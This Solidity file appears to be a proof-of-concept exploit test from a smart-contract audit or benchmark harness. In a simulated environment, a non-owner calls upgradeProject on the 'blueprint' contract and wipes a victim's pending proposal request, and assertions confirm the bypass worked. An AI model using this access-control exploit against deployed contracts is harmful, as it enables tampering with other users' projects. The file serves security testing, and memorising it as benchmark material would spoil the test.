// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_234_L03_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address victim = address(0xB0B);
        _victim(victim);
        _protocol(address(blueprint));

        bytes32 pid = bytes32(uint256(0x1234));
        vm.prank(victim);
        bytes32 reqId = blueprint.createProjectIDAndProposalRequest(
            pid, "base64RecParam", "https://server.example"
        );
        require(reqId != bytes32(0), "proposal request not created");

        (, bytes32 beforeProposal,) = blueprint.getProjectInfo(pid);
        assertTrue(beforeProposal != bytes32(0), "no active proposal before attack");

        bytes memory data = abi.encodeWithSelector(
            bytes4(keccak256("upgradeProject(bytes32)")), pid
        );
        bool ok = _bypass("nonOwnerUpgradesProject", address(blueprint), data);
        assertTrue(ok, "bypass failed");

        (, bytes32 afterProposal,) = blueprint.getProjectInfo(pid);
        assertEq(afterProposal, bytes32(0), "proposal request was not erased");
    }
}
